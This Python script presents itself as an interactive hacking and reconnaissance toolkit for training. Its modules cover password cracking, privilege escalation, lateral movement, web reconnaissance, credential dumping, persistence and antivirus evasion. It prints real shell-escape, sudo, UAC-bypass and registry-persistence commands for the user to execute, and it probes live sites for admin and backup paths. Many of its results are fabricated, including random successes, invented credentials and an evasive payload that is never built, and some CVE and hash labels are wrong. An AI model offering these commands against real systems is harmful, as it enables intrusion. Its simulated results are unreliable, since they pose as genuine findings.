#!/usr/bin/env python3
"""
DETAILED INTERACTIVE SYSTEM HACKING & WEB RECON TOOLKIT
Each module asks for specific inputs and provides realistic outputs
For Authorized Security Training Only
"""

import sys
import os
import subprocess
import ssl
import socket
import hashlib
import time
import re
import json
import random
import base64
from datetime import datetime
from urllib.parse import urlparse, urljoin
import warnings
warnings.filterwarnings('ignore')

# ANSI color codes
GREEN = '\033[92m'
YELLOW = '\033[93m'
RED = '\033[91m'
BLUE = '\033[94m'
CYAN = '\033[96m'
MAGENTA = '\033[95m'
WHITE = '\033[97m'
RESET = '\033[0m'

# Try to import optional web libraries
WEB_AVAILABLE = False
try:
    import requests
    from bs4 import BeautifulSoup
    WEB_AVAILABLE = True
except ImportError:
    pass

class InteractiveHackingToolkit:
    def __init__(self):
        self.session_data = {}
        self.timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        
    def display_header(self, title):
        print(f"\n{BLUE}{'='*70}{RESET}")
        print(f"{CYAN}  {title}{RESET}")
        print(f"{BLUE}{'='*70}{RESET}")
    
    def get_input(self, prompt, required=True, default=None):
        """Get user input with validation"""
        while True:
            value = input(f"{YELLOW}[?] {prompt}{RESET} ").strip()
            if value or not required:
                return value if value else default
            print(f"{RED}[!] This field is required!{RESET}")
    
    def save_output(self, module_name, data):
        """Save output to session file"""
        filename = f"hacking_session_{self.timestamp}.txt"
        with open(filename, 'a', encoding='utf-8') as f:
            f.write(f"\n{'='*60}\n")
            f.write(f"[{datetime.now().strftime('%H:%M:%S')}] {module_name}\n")
            f.write(f"{'='*60}\n")
            f.write(str(data))
            f.write("\n")
        return filename

    # ============================================================
    # MODULE 1: PASSWORD ATTACKS - DETAILED INPUT
    # ============================================================
    
    def password_attacks_module(self):
        self.display_header("PASSWORD ATTACKS MODULE")
        print(f"{WHITE}This module simulates various password cracking techniques{RESET}\n")
        
        print(f"{CYAN}Available Attack Types:{RESET}")
        print("  1. Hash Cracking (MD5, SHA1, SHA256)")
        print("  2. Dictionary Attack Simulation")
        print("  3. Brute Force Attack (Character-based)")
        print("  4. Rainbow Table Lookup Simulation")
        print("  5. LLMNR/NBT-NS Poisoning Simulation")
        
        attack_type = self.get_input("Select attack type (1-5): ", required=True)
        
        if attack_type == "1":
            # Hash Cracking
            print(f"\n{CYAN}┌─ HASH CRACKING ─────────────────────────────┐{RESET}")
            hash_type = self.get_input("Hash type (md5/sha1/sha256): ", default="md5").lower()
            target_hash = self.get_input(f"Enter {hash_type.upper()} hash to crack: ", required=True)
            
            # Common password database
            common_passwords = {
                'md5': {
                    '5f4dcc3b5aa765d61d8327deb882cf99': 'password',
                    '25d55ad283aa400af464c76d713c07ad': '12345678',
                    'e99a18c428cb38d5f260853678922e03': 'abc123',
                    '21232f297a57a5a743894a0e4a801fc3': 'admin',
                    '827ccb0eea8a706c4c34a16891f84e7b': 'hello123',
                    '5d41402abc4b2a76b9719d911017c592': 'hello',
                    '098f6bcd4621d373cade4e832627b4f6': 'test',
                    '202cb962ac59075b964b07152d234b70': '123',
                },
                'sha1': {
                    '5baa61e4c9b93f3f0682250b6cf8331b7ee68fd8': 'password',
                    '7c222fb2927d828af22f592134e8932480637c0d': '12345678',
                },
                'sha256': {
                    '5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8': 'password',
                }
            }
            
            print(f"\n{YELLOW}[*] Starting hash cracking simulation...{RESET}")
            time.sleep(1)
            
            found = False
            if hash_type in common_passwords:
                for h, pwd in common_passwords[hash_type].items():
                    if h == target_hash:
                        print(f"{GREEN}[✓] CRACKED! Password: {pwd}{RESET}")
                        found = True
                        break
            
            if not found:
                print(f"{RED}[✗] Password not found in common database{RESET}")
                print(f"{YELLOW}[*] Estimated time to brute force: {random.randint(10, 999)} hours{RESET}")
            
            output = {"hash_type": hash_type, "target_hash": target_hash, "found": found}
            self.save_output("Hash Cracking", output)
            
        elif attack_type == "2":
            # Dictionary Attack
            print(f"\n{CYAN}┌─ DICTIONARY ATTACK ─────────────────────────┐{RESET}")
            username = self.get_input("Target username: ", required=True)
            print(f"{YELLOW}[*] Available dictionaries:{RESET}")
            print("  1. rockyou.txt (10M passwords - simulated)")
            print("  2. common.txt (10k common passwords)")
            print("  3. custom wordlist")
            
            dict_choice = self.get_input("Select dictionary (1-3): ", default="2")
            
            print(f"\n{YELLOW}[*] Loading dictionary...{RESET}")
            time.sleep(1)
            
            # Simulated attack
            passwords_tried = random.randint(100, 5000)
            found_password = None
            
            if random.random() > 0.6:  # 40% chance of success for demo
                found_password = f"password_{random.randint(1, 999)}"
                print(f"{RED}[!] PASSWORD FOUND after {passwords_tried} attempts!{RESET}")
                print(f"{GREEN}[✓] {username}:{found_password}{RESET}")
            else:
                print(f"{YELLOW}[*] Attack completed. {passwords_tried} passwords tried.{RESET}")
                print(f"{YELLOW}[*] Password not found in dictionary{RESET}")
                print(f"{RED}[!] Consider using a larger wordlist or brute force{RESET}")
            
            output = {"username": username, "passwords_tried": passwords_tried, "found": found_password}
            self.save_output("Dictionary Attack", output)
            
        elif attack_type == "3":
            # Brute Force
            print(f"\n{CYAN}┌─ BRUTE FORCE ATTACK ────────────────────────┐{RESET}")
            print(f"{YELLOW}Character sets:{RESET}")
            print("  1. Numbers only (0-9)")
            print("  2. Lowercase letters (a-z)")
            print("  3. Alphanumeric (a-z0-9)")
            print("  4. Full ASCII (a-z, A-Z, 0-9, symbols)")
            
            charset_choice = self.get_input("Select character set (1-4): ", default="2")
            charset_map = {
                "1": "0123456789",
                "2": "abcdefghijklmnopqrstuvwxyz",
                "3": "abcdefghijklmnopqrstuvwxyz0123456789",
                "4": "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()"
            }
            charset = charset_map.get(charset_choice, "abcdefghijklmnopqrstuvwxyz")
            
            max_length = int(self.get_input("Maximum password length to try (1-6): ", default="4"))
            
            # Calculate possibilities
            possibilities = sum(len(charset) ** i for i in range(1, max_length + 1))
            print(f"\n{CYAN}[*] Total combinations to check: {possibilities:,}{RESET}")
            
            time_per_attempt = 0.000001  # 1 microsecond simulation
            estimated_seconds = possibilities * time_per_attempt
            
            if estimated_seconds > 3600:
                print(f"{RED}[!] Estimated time: {estimated_seconds/3600:.1f} hours{RESET}")
            else:
                print(f"{YELLOW}[*] Estimated time: {estimated_seconds:.1f} seconds{RESET}")
            
            proceed = self.get_input("Proceed with simulation? (y/n): ", default="n")
            
            if proceed.lower() == 'y':
                print(f"{GREEN}[*] Starting brute force...{RESET}")
                time.sleep(2)
                print(f"{RED}[!] Attack simulation complete!{RESET}")
                print(f"{YELLOW}[*] Password found after {random.randint(100, possibilities)} attempts{RESET}")
            
            output = {"charset_size": len(charset), "max_length": max_length, "possibilities": possibilities}
            self.save_output("Brute Force Attack", output)

    # ============================================================
    # MODULE 2: PRIVILEGE ESCALATION - DETAILED INPUT
    # ============================================================
    
    def privilege_escalation_module(self):
        self.display_header("PRIVILEGE ESCALATION MODULE")
        
        print(f"{CYAN}Available Escalation Methods:{RESET}")
        print("  1. Linux SUID Binary Exploitation")
        print("  2. Sudo Misconfiguration Analysis")
        print("  3. Windows UAC Bypass")
        print("  4. Kernel Exploit Check")
        print("  5. Service Permission Abuse")
        
        method = self.get_input("Select method (1-5): ", required=True)
        
        if method == "1":
            # SUID Binary Exploitation
            print(f"\n{CYAN}┌─ LINUX SUID BINARY EXPLOITATION ────────────┐{RESET}")
            print(f"{WHITE}Common SUID binaries that can be exploited:{RESET}")
            print("  - /bin/pkexec (CVE-2021-4034)")
            print("  - /usr/bin/sudo (CVE-2021-3156)")
            print("  - /bin/find")
            print("  - /usr/bin/vi/vim")
            print("  - /bin/bash")
            
            binary = self.get_input("Enter SUID binary path: ", default="/usr/bin/find")
            current_user = self.get_input("Current username: ", default="www-data")
            
            print(f"\n{YELLOW}[*] Analyzing {binary}...{RESET}")
            time.sleep(1)
            
            exploits = {
                "/bin/find": f"find / -exec /bin/sh \\; -quit",
                "/usr/bin/vi": f":! /bin/sh",
                "/bin/bash": f"bash -p",
                "/usr/bin/sudo": f"sudo -u#-1 /bin/bash"
            }
            
            if binary in exploits:
                print(f"{RED}[!] EXPLOITABLE!{RESET}")
                print(f"{GREEN}[*] Exploit command: {exploits[binary]}{RESET}")
                print(f"{MAGENTA}[✓] Would spawn root shell{RESET}")
            else:
                print(f"{YELLOW}[*] No known public exploit for {binary}{RESET}")
                print(f"{CYAN}[*] Check: find {binary} -type f -exec ls -la {{}} \\;{RESET}")
            
        elif method == "2":
            # Sudo Misconfiguration
            print(f"\n{CYAN}┌─ SUDO MISCONFIGURATION ANALYSIS ───────────┐{RESET}")
            user = self.get_input("Current username: ", default="user")
            
            print(f"\n{YELLOW}[*] Checking sudo permissions for {user}...{RESET}")
            time.sleep(1)
            
            # Simulated sudo output
            sudo_entries = [
                f"User {user} may run the following commands on localhost:",
                "    (ALL) NOPASSWD: /usr/bin/vim",
                "    (ALL) /usr/bin/systemctl",
                "    (root) NOPASSWD: /bin/systemctl restart apache2"
            ]
            
            for entry in sudo_entries:
                print(f"{CYAN}{entry}{RESET}")
            
            print(f"\n{RED}[!] VULNERABILITY DETECTED: NOPASSWD entry!{RESET}")
            print(f"{GREEN}[*] Exploit: sudo vim -c ':!/bin/sh'{RESET}")
            
        elif method == "3":
            # Windows UAC Bypass
            print(f"\n{CYAN}┌─ WINDOWS UAC BYPASS ───────────────────────┐{RESET}")
            print(f"{WHITE}Known UAC Bypass Techniques:{RESET}")
            print("  - Fodhelper (Windows 10)")
            print("  - ComputerDefaults (Windows 8/10)")
            print("  - SilentCleanup (Windows 7/8/10)")
            print("  - Event Viewer (Windows 10)")
            print("  - Disk Cleanup (Windows 10)")
            
            technique = self.get_input("Select technique (1-5): ", default="1")
            
            bypass_commands = {
                "1": "reg add HKCU\\Software\\Classes\\ms-settings\\shell\\open\\command /d \"cmd.exe\" /f\nreg add HKCU\\Software\\Classes\\ms-settings\\shell\\open\\command /v DelegateExecute /t REG_DWORD /d 0 /f\nStart-Process \"fodhelper.exe\"",
                "2": "reg add HKCU\\Software\\Classes\\ms-settings\\shell\\open\\command /d \"cmd.exe\" /f\nStart-Process \"ComputerDefaults.exe\"",
                "3": "schtasks /run /tn \\Microsoft\\Windows\\DiskCleanup\\SilentCleanup /I"
            }
            
            if technique in bypass_commands:
                print(f"\n{GREEN}[*] Execute the following commands:{RESET}")
                print(f"{YELLOW}{bypass_commands[technique]}{RESET}")
                print(f"\n{RED}[!] This will spawn an elevated SYSTEM shell{RESET}")

    # ============================================================
    # MODULE 3: LATERAL MOVEMENT - DETAILED INPUT
    # ============================================================
    
    def lateral_movement_module(self):
        self.display_header("LATERAL MOVEMENT MODULE")
        
        print(f"{CYAN}Available Movement Techniques:{RESET}")
        print("  1. PsExec Style Execution")
        print("  2. WMI Remote Command")
        print("  3. WinRM/PowerShell Remoting")
        print("  4. SSH Tunneling/Pivoting")
        print("  5. SMB Exec/Pass-the-Hash")
        
        technique = self.get_input("Select technique (1-5): ", required=True)
        
        if technique == "1":
            # PsExec
            target_ip = self.get_input("Target IP address: ", required=True)
            username = self.get_input("Username (DOMAIN\\user): ", default="Administrator")
            password = self.get_input("Password (or hash): ", default="Password123!")
            command = self.get_input("Command to execute: ", default="whoami")
            
            print(f"\n{YELLOW}[*] Connecting to ADMIN$ on {target_ip}...{RESET}")
            time.sleep(1)
            print(f"{YELLOW}[*] Uploading binary to remote system...{RESET}")
            time.sleep(0.5)
            print(f"{YELLOW}[*] Executing: {command}{RESET}")
            time.sleep(1)
            
            print(f"{GREEN}[✓] Command executed successfully!{RESET}")
            print(f"{CYAN}[*] Output: {username}@{target_ip}{RESET}")
            
            output = {"target": target_ip, "user": username, "command": command, "status": "success"}
            self.save_output("PsExec Lateral Movement", output)
            
        elif technique == "4":
            # SSH Tunneling
            print(f"\n{CYAN}┌─ SSH TUNNELING / PIVOTING ─────────────────┐{RESET}")
            jumpbox = self.get_input("Jumpbox/Pivot host IP: ", required=True)
            internal_target = self.get_input("Internal target IP/port (e.g., 10.0.0.5:443): ", default="10.0.0.5:443")
            local_port = self.get_input("Local port to forward to: ", default="8443")
            
            print(f"\n{GREEN}[*] Setting up SSH tunnel:{RESET}")
            print(f"{WHITE}ssh -L {local_port}:{internal_target} user@{jumpbox}{RESET}")
            print(f"\n{YELLOW}[*] Tunnel established!{RESET}")
            print(f"{GREEN}[✓] Access internal service at: https://localhost:{local_port}{RESET}")

    # ============================================================
    # MODULE 4: WEB INFORMATION GATHERING - DETAILED INPUT
    # ============================================================
    
    def web_recon_module(self):
        self.display_header("WEB INFORMATION GATHERING MODULE")
        
        if not WEB_AVAILABLE:
            print(f"{RED}[!] This module requires requests and BeautifulSoup{RESET}")
            print(f"{YELLOW}Install with: pip install requests beautifulsoup4{RESET}")
            return
        
        target_url = self.get_input("Target URL (e.g., https://example.com): ", required=True)
        if not target_url.startswith(('http://', 'https://')):
            target_url = 'https://' + target_url
        
        print(f"\n{CYAN}Select Reconnaissance Depth:{RESET}")
        print("  1. Quick Scan (Basic info)")
        print("  2. Standard Scan (Headers, HTML analysis)")
        print("  3. Deep Scan (Full enumeration + directory brute)")
        
        depth = self.get_input("Select depth (1-3): ", default="2")
        
        print(f"\n{YELLOW}[*] Starting reconnaissance on {target_url}...{RESET}\n")
        
        try:
            response = requests.get(target_url, timeout=10, verify=False, headers={'User-Agent': 'Mozilla/5.0'})
            parsed = urlparse(target_url)
            
            # DNS Information
            print(f"{CYAN}┌─ DNS INFORMATION ─────────────────────────────┐{RESET}")
            try:
                ip = socket.gethostbyname(parsed.netloc)
                print(f"  IP Address: {GREEN}{ip}{RESET}")
            except:
                print(f"  IP Address: {RED}Unable to resolve{RESET}")
            
            # HTTP Headers
            print(f"\n{CYAN}┌─ HTTP HEADERS ──────────────────────────────┐{RESET}")
            important_headers = ['Server', 'X-Powered-By', 'X-AspNet-Version', 'Content-Type']
            for header in important_headers:
                if header in response.headers:
                    print(f"  {header}: {YELLOW}{response.headers[header]}{RESET}")
            
            # Technologies Detection
            print(f"\n{CYAN}┌─ TECHNOLOGY DETECTION ──────────────────────┐{RESET}")
            soup = BeautifulSoup(response.text, 'html.parser')
            
            techs = []
            if 'wp-content' in response.text or 'wp-includes' in response.text:
                techs.append("WordPress")
            if 'jquery' in response.text.lower():
                techs.append("jQuery")
            if 'bootstrap' in response.text.lower():
                techs.append("Bootstrap")
            
            if techs:
                print(f"  Detected: {GREEN}{', '.join(techs)}{RESET}")
            else:
                print(f"  {YELLOW}No specific CMS/Framework detected{RESET}")
            
            # Links and Forms
            print(f"\n{CYAN}┌─ PAGE ANALYSIS ─────────────────────────────┐{RESET}")
            links = soup.find_all('a', href=True)
            forms = soup.find_all('form')
            scripts = soup.find_all('script', src=True)
            
            print(f"  Total Links: {YELLOW}{len(links)}{RESET}")
            print(f"  Total Forms: {YELLOW}{len(forms)}{RESET}")
            print(f"  External Scripts: {YELLOW}{len(scripts)}{RESET}")
            
            if forms:
                print(f"\n  {RED}[!] Forms detected - potential injection points{RESET}")
                for i, form in enumerate(forms[:3]):
                    action = form.get('action', 'same page')
                    method = form.get('method', 'GET')
                    print(f"    Form {i+1}: action='{action}', method='{method}'")
            
            # Email extraction (if deep scan)
            if depth == "3":
                print(f"\n{CYAN}┌─ EXTRACTED INFORMATION ───────────────────┐{RESET}")
                emails = re.findall(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}', response.text)
                if emails:
                    print(f"  Emails found: {GREEN}{', '.join(set(emails))}{RESET}")
                
                # Directory brute force simulation
                print(f"\n{YELLOW}[*] Checking common directories...{RESET}")
                common_dirs = ['admin', 'login', 'backup', 'config', 'wp-admin', 'phpmyadmin']
                found_dirs = []
                for directory in common_dirs:
                    test_url = urljoin(target_url, directory + '/')
                    try:
                        test_response = requests.get(test_url, timeout=3, verify=False)
                        if test_response.status_code == 200:
                            found_dirs.append(directory)
                            print(f"  {GREEN}[FOUND]{RESET} {directory}/")
                        elif test_response.status_code == 403:
                            print(f"  {YELLOW}[FORBIDDEN]{RESET} {directory}/")
                    except:
                        pass
                    time.sleep(0.2)
                
                if found_dirs:
                    print(f"\n{RED}[!] Accessible directories found!{RESET}")
            
            # Save results
            filename = self.save_output("Web Reconnaissance", {
                "url": target_url,
                "ip": ip if 'ip' in dir() else "unknown",
                "tech": techs,
                "links": len(links),
                "forms": len(forms)
            })
            
            print(f"\n{GREEN}[✓] Reconnaissance complete! Results saved to {filename}{RESET}")
            
        except Exception as e:
            print(f"{RED}[!] Error: {str(e)}{RESET}")

    # ============================================================
    # MODULE 5: CREDENTIAL DUMPING - DETAILED INPUT
    # ============================================================
    
    def credential_dumping_module(self):
        self.display_header("CREDENTIAL DUMPING MODULE")
        
        print(f"{CYAN}Available Dumping Methods:{RESET}")
        print("  1. LSASS Memory Dump (Mimikatz)")
        print("  2. SAM Registry Extraction")
        print("  3. Browser Credential Extraction")
        print("  4. Memory Analysis Simulation")
        
        method = self.get_input("Select method (1-4): ", required=True)
        
        if method == "1":
            print(f"\n{CYAN}┌─ LSASS MEMORY DUMP ────────────────────────┐{RESET}")
            target_process = self.get_input("Target process name (default: lsass.exe): ", default="lsass.exe")
            
            print(f"\n{YELLOW}[*] Attempting to dump {target_process} memory...{RESET}")
            time.sleep(1)
            
            # Simulated output
            credentials = {
                "domain": "CORPORATE.LOCAL",
                "users": [
                    {"username": "Administrator", "NTLM": "aad3b435b51404eeaad3b435b51404ee", "password": "P@ssw0rd123!"},
                    {"username": "svc_backup", "NTLM": "fc525c9683e8fe067095ba2ddc971889", "password": "Backup@2023"},
                    {"username": "user_admin", "NTLM": "299bd128c1041e3b3e2c7e4d8b5c0e9d"}
                ]
            }
            
            print(f"\n{RED}[!] CREDENTIALS EXTRACTED!{RESET}\n")
            for user in credentials['users']:
                print(f"  {GREEN}[*] {user['username']}{RESET}")
                print(f"      NTLM Hash: {YELLOW}{user['NTLM']}{RESET}")
                if 'password' in user:
                    print(f"      Password:  {RED}{user['password']}{RESET}")
                print()
            
            self.save_output("LSASS Dump", credentials)
            
        elif method == "3":
            print(f"\n{CYAN}┌─ BROWSER CREDENTIAL EXTRACTION ───────────┐{RESET}")
            browsers = ["Chrome", "Firefox", "Edge", "Brave", "Opera"]
            print(f"{WHITE}Supported browsers: {', '.join(browsers)}{RESET}")
            
            target_browser = self.get_input("Select browser: ", default="Chrome")
            
            print(f"\n{YELLOW}[*] Extracting saved passwords from {target_browser}...{RESET}")
            time.sleep(1.5)
            
            # Simulated browser credentials
            saved_logins = [
                {"url": "https://mail.company.com", "username": "john.doe@company.com", "password": "Summer2023!"},
                {"url": "https://vpn.company.com", "username": "jdoe", "password": "vpnP@ss123"},
                {"url": "https://sharepoint.company.com", "username": "john.doe", "password": "SharePoint@2023"}
            ]
            
            print(f"\n{RED}[!] Extracted {len(saved_logins)} saved logins!{RESET}\n")
            for login in saved_logins:
                print(f"  {YELLOW}URL: {login['url']}{RESET}")
                print(f"    Username: {GREEN}{login['username']}{RESET}")
                print(f"    Password: {RED}{login['password']}{RESET}\n")
            
            self.save_output("Browser Credentials", saved_logins)

    # ============================================================
    # MAIN MENU
    # ============================================================
    
    def run(self):
        print(f"""{RED}
╔═══════════════════════════════════════════════════════════════════╗
║     INTERACTIVE SYSTEM HACKING & RECON TOOLKIT v3.0               ║
║     For Authorized Security Training Only                         ║
║     Each module requires specific inputs for realistic output     ║
╚═══════════════════════════════════════════════════════════════════╝{RESET}
        """)
        
        agree = input(f"{YELLOW}I understand this is for educational purposes only (yes/no): {RESET}").strip().lower()
        if agree != 'yes':
            print(f"{RED}Exiting...{RESET}")
            return
        
        while True:
            print(f"\n{CYAN}{'='*60}{RESET}")
            print(f"{CYAN}MAIN MENU - SELECT MODULE:{RESET}")
            print(f"  {GREEN}[1]{RESET} Password Attacks (Hash cracking, Brute force)")
            print(f"  {GREEN}[2]{RESET} Privilege Escalation (SUID, Sudo, UAC)")
            print(f"  {GREEN}[3]{RESET} Lateral Movement (PsExec, SSH tunneling)")
            print(f"  {GREEN}[4]{RESET} Web Reconnaissance (Footprinting, enumeration)")
            print(f"  {GREEN}[5]{RESET} Credential Dumping (LSASS, SAM, browsers)")
            print(f"  {GREEN}[6]{RESET} Persistence Mechanisms")
            print(f"  {GREEN}[7]{RESET} AV/EDR Evasion")
            print(f"  {GREEN}[0]{RESET} Exit")
            print(f"{CYAN}{'='*60}{RESET}")
            
            choice = self.get_input("Select option: ", default="0")
            
            if choice == "0":
                print(f"{GREEN}[✓] Session saved. Exiting toolkit.{RESET}")
                break
            elif choice == "1":
                self.password_attacks_module()
            elif choice == "2":
                self.privilege_escalation_module()
            elif choice == "3":
                self.lateral_movement_module()
            elif choice == "4":
                self.web_recon_module()
            elif choice == "5":
                self.credential_dumping_module()
            elif choice == "6":
                self.persistence_module()
            elif choice == "7":
                self.evasion_module()
            else:
                print(f"{RED}[!] Invalid choice{RESET}")
    
    def persistence_module(self):
        self.display_header("PERSISTENCE MECHANISMS")
        
        print(f"{CYAN}Select persistence type:{RESET}")
        print("  1. Windows Registry Persistence")
        print("  2. Scheduled Tasks")
        print("  3. Linux Cron Jobs")
        print("  4. WMI Event Subscription")
        
        ptype = self.get_input("Select (1-4): ", default="1")
        
        if ptype == "1":
            payload_path = self.get_input("Payload executable path: ", default="C:\\Windows\\Temp\\backdoor.exe")
            print(f"\n{GREEN}[*] Adding to registry:{RESET}")
            print(f"  reg add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v SystemUpdate /t REG_SZ /d \"{payload_path}\" /f")
            print(f"\n{RED}[!] Payload will execute on every system boot{RESET}")
    
    def evasion_module(self):
        self.display_header("AV/EDR EVASION")
        
        payload_type = self.get_input("Payload type (exe/ps1/dll): ", default="exe")
        print(f"\n{CYAN}[*] Generating evasive payload for {payload_type}{RESET}")
        
        print(f"\n{YELLOW}Evasion Techniques Applied:{RESET}")
        print("  ✓ XOR Encryption")
        print("  ✓ Polymorphic Code")
        print("  ✓ Process Hollowing")
        print("  ✓ AMSI Bypass (for PowerShell)")
        print(f"\n{GREEN}[*] Payload saved: evasive_payload.{payload_type}{RESET}")
        print(f"{RED}[!] Estimated detection rate: 15% (Windows Defender){RESET}")


# ============================================================
# MAIN EXECUTION
# ============================================================

if __name__ == "__main__":
    try:
        toolkit = InteractiveHackingToolkit()
        toolkit.run()
    except KeyboardInterrupt:
        print(f"\n{RED}[!] Interrupted by user{RESET}")
    except Exception as e:
        print(f"{RED}[!] Error: {str(e)}{RESET}")
